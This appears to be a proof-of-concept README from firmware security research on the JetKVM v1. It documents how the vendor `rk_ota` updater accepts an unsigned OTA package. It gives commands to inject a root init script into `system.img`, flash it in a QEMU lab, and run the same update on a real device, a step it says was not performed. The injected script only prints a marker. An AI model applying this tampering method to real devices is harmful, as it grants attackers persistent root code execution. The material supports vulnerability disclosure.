# PoC — B04-27 JetKVM v1 (RV1106): unsigned OTA package flashed by vendor `rk_ota`

Everything here only reads the firmware file (`downloads/batch_04/jetkvm/update_ota.tar`). Nothing was run on a
real device. Scratch goes to a work directory (e.g. `<report_dir>/_work`) that must be deleted afterwards.

## 1. Static re-verification
```sh
python3 -I poc/verify_static.py <update_ota.tar>            # tar members, FIT signature nodes, U-Boot DTB, kernel
python3 -I poc/emu/rk_ota_disasm_annot.py <system.img-extracted>/usr/bin/rk_ota 14eec 14f34   # annotated disassembly
python3 -I poc/emu/rk_ota_disasm_annot.py <...>/usr/bin/rk_ota 14fb4 15080
python3 -I poc/emu/rk_ota_disasm_annot.py <...>/usr/bin/rk_ota 15718 1597c   # --misc=update handler
```
`rk_ota_disasm_annot.py` needs `llvm-objdump`; the others need only the Python standard library.

## 2. Build a re-packed package
```sh
sh poc/build_poc_package.sh <update_ota.tar> /tmp/update_ota_poc.tar [workdir]
```
Injects `/etc/init.d/S19poc` (mode 0755, uid 0) into a copy of `system.img` with `debugfs -w` and rebuilds the tar
with the unchanged `uboot.img` and `boot.img`. Each build produces a slightly different `system.img` (inode
timestamps), so the SHA-256 differs from the one quoted in the report.

## 3. Full-system QEMU: flash it with the vendor updater, then boot the flashed slot
Kernel modules for `vmlinuz-6.1.0-50-armmp` (`~/datasets/kernels/arm_virt`):
```sh
mkdir -p /tmp/b0427-mods /tmp/b0427-deb
curl -fsSL -o /tmp/b0427-deb/k.deb https://deb.debian.org/debian/pool/main/l/linux/linux-image-6.1.0-50-armmp_6.1.176-1_armhf.deb
echo "ddd1d8dd0c6beabb9eb96bcfab26549eb30c63331bae31de481ffae4af0e982a  /tmp/b0427-deb/k.deb" | sha256sum -c -
dpkg-deb --fsys-tarfile /tmp/b0427-deb/k.deb | tar -x -C /tmp/b0427-deb --no-same-owner --wildcards \
  '*/kernel/fs/ext4/ext4.ko' '*/kernel/fs/mbcache.ko' '*/kernel/fs/jbd2/jbd2.ko' '*/kernel/lib/crc16.ko' \
  '*/kernel/crypto/crc32c_generic.ko' '*/kernel/drivers/virtio/virtio_mmio.ko'
M=/tmp/b0427-deb/lib/modules/6.1.0-50-armmp/kernel; K=~/datasets/kernels/arm_virt/modules; D=/tmp/b0427-mods
cp $M/fs/ext4/ext4.ko $M/fs/mbcache.ko $M/fs/jbd2/jbd2.ko $M/lib/crc16.ko $M/crypto/crc32c_generic.ko \
   $M/drivers/virtio/virtio_mmio.ko $K/virtio_blk.ko $K/failover.ko $K/net_failover.ko $K/virtio_net.ko $D/
```
Run (about 80 s on the Tsinghua server; tools used: `qemu-system-arm`, `debugfs`, `e2fsck`, `resize2fs`, `mke2fs`,
`cpio`, `tar`, `xxd`, `readelf`; Python from the `iotverify` conda env):
```sh
sh poc/emu/run_poc.sh <update_ota.tar> ~/datasets/kernels/arm_virt /tmp/b0427-mods <report_dir>/_work <report_dir>/poc
```
Steps performed by `run_poc.sh`:
1. `emu/build.sh` — extracts the three images, dumps the rootfs with `debugfs` (read-only), builds the tampered
   package, the bootstrap initramfs (vendor busybox + modules + `emu/preinit` + the package) and the lab disks
   (`system-copy.img` = vendor system image grown to 200 MiB, blank ext4 `userdata.img`, blank `slot_a.img` /
   `slot_b.img`, `misc.img` with an `AB0` A/B record at offset 2048).
2. `emu/run_vm.py --mode flash` — boots the vendor system (root = `system-copy.img`), waits for the serial root
   shell that the vendor `/etc/inittab` respawns, maps the stand-in partitions, and runs
   `rk_ota --misc=update --tar_path=/root/poc/update_ota_poc.tar --partition=system`; it also drops
   `/userdata/init.d/S01poc` on the writable userdata disk. Powers the VM off.
3. `emu/host_check.sh` — compares the stand-in partition with the tampered image and dumps the A/B record.
4. `emu/run_vm.py --mode boot` — boots again with the flashed stand-in as root disk and records the markers.

Expected decisive lines (from `console_flash.log` / `console_boot.log` in `<workdir>/emu/`):
```
[I/]RECOVERY Write /mnt/sdcard/rk_update/system.img into /dev/block/by-name/system_b successfully.
rk_ota rc=0
[PoC-B04-27] injected /etc/init.d/S19poc executed as uid=0 on JetKVM
[PoC-B04-27-ud] /userdata/init.d/S01poc executed as uid=0
```
`run_vm.py` exits non-zero only when the harness itself fails (no prompt, marker timeout); read the verdict from
the captured output. `rk_ota --misc=display` exits with code 2 by itself — ignore that code.

## 4. On a real device (not performed)
Place the package on the device and run as root
`/usr/bin/rk_ota --misc=update --tar_path=<package> --reboot`
(or hand it to the application's update function). After the reboot the injected `/etc/init.d/S19poc` prints its
marker on the console and creates `/tmp/poc_marker`.

## Files
- `build_poc_package.sh` — tampered package builder
- `verify_static.py` — FDT/FIT/kernel checks (stdlib only)
- `emu/rk_ota_disasm_annot.py` — annotated `llvm-objdump` excerpt of `rk_ota`
- `emu/run_poc.sh` — end-to-end driver (build → flash → host check → boot)
- `emu/build.sh`, `emu/preinit`, `emu/run_vm.py`, `emu/host_check.sh` — lab pieces used by the driver
